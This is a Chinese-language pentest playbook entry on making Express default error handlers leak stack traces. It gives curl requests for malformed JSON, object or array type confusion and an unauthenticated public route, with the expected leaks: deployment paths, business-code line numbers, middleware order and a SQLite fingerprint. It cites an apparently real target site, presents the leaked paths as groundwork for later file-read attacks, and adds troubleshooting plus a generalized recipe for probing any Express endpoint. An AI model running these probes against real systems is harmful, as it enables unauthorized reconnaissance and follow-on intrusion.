# Express 默认错误处理器（NODE_ENV 非生产）：类型混淆泄露业务代码行号/中间件链/部署路径

姊妹条目：畸形 JSON 触发法见「dcgame.club /api/h5/wxlogin 畸形 JSON 触发 Express 默认错误处理器回显完整堆栈与部署路径」（finding 289，只到 body-parser 库文件层）。本条增加了类型混淆触发法——栈帧落在业务源码文件，泄露业务行号与中间件挂载顺序，且证明未鉴权公开路由同样可触发。

## 前置条件
- Node.js/Express，NODE_ENV 非 production（默认错误处理器以 HTML `<pre>` 回显 err.stack）；
- 存在匿名可达接口（无需任何账号/凭据）：
  - 管理端登录接口（本例 POST /api/admin/login，接受 JSON body）；
  - 公开接口（本例 GET /api/goods/list，接受数组/对象型 query 参数）；
- 业务 SQL 走命名参数绑定，报错指纹为 `Unknown named parameter 'x'`（SQLite 系）。

## 手法A：畸形 JSON → body-parser 层堆栈（库文件行号 + 部署绝对路径）
```bash
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST \
  --data-binary '{' https://<TARGET>/api/admin/login
```
判据：HTTP 400 + text/html + `<pre>SyntaxError: Expected property name or '}' in JSON at position 1` + `at parse (/home/ubuntu/<项目>/server/node_modules/body-parser/lib/types/json.js:96:19)`。
（实测本例泄露部署绝对路径 /home/ubuntu/dcwangyu/server）

## 手法B：类型混淆（对象值）→ SQLite 命名参数绑定错误（业务代码行号 + 中间件链）
```bash
curl -sk --noproxy '*' -H 'Content-Type: application/json' -X POST \
  --data '{"username":{"a":1},"password":"x"}' https://<TARGET>/api/admin/login
```
判据：HTTP 200 + `<pre>Error: Unknown named parameter 'a'` + `at /home/ubuntu/<项目>/server/src/app.js:1976:85` + `at Layer.handle [as handle_request] (.../express/lib/router/layer.js:95:5)`。
价值：栈帧落在**业务文件**——拿到真实业务行号与中间件挂载顺序；`Unknown named parameter` 同步确认底层为 SQLite。

## 手法C：公开未鉴权路由同样可触发（数组参数）→ 影响面 + 行号映射
```bash
curl -sk --noproxy '*' 'https://<TARGET>/api/goods/list?zone_id[]=1'
```
判据：HTTP 200 + `<pre>Error: Unknown named parameter '0'` + `at /home/ubuntu/<项目>/server/src/app.js:436:71`。
价值：数组 query 参数绕过类型校验直接进 DB 绑定层；证明影响面覆盖**未鉴权路由**——零凭据、零风险即可按报错行号映射 app.js 的路由→处理函数布局（本例 436 行=goods 列表、1976 行=admin 登录）。

## 复用价值
- 业务代码行号 + 中间件链 → 源码结构测绘，为后续审计/定位接口实现提供坐标；
- 部署绝对路径 → 后续 LFI/任意文件读按此拼路径；
- `Unknown named parameter` 指纹 → 确认 SQLite（命名参数绑定风格）；
- 与姊妹条目同一根因（NODE_ENV 非生产 + 默认错误处理器），本条打法更深入一层。

## 失败时的常见原因
1. 走了环境代理 → 502/代理合成响应污染判定，务必 `--noproxy '*'` 直连；
2. NODE_ENV=production → 默认处理器不回显 stack（只回 err.message 或笼统页面）；
3. 接口前置参数校验（zod/joi 等）→ 类型混淆被应用自己的 4xx JSON 信封兜底拦截，换其他接口/参数位试；
4. 业务 SQL 用位置参数而非命名参数 → 报错文案不同，但堆栈仍可能回显（同样有价值）；
5. 数组参数被框架吞掉（qs/express query 解析配置）→ 改用对象值 `{"a":1}` 路径（手法B）。

## 泛化打法
任意接受 JSON body 或 query 参数的 Express 接口都值得双手法各探一发：① 截断 JSON `{'`；② 把某标量字段值换成 `{"a":1}`（对象）或 `name[]=1`（数组）。凡响应回 `<pre>` + 绝对路径/行号即命中。匿名、单请求、零副作用，侦察成本低、收益稳定（部署路径 + 业务行号 + 中间件结构 + DB 指纹四合一）。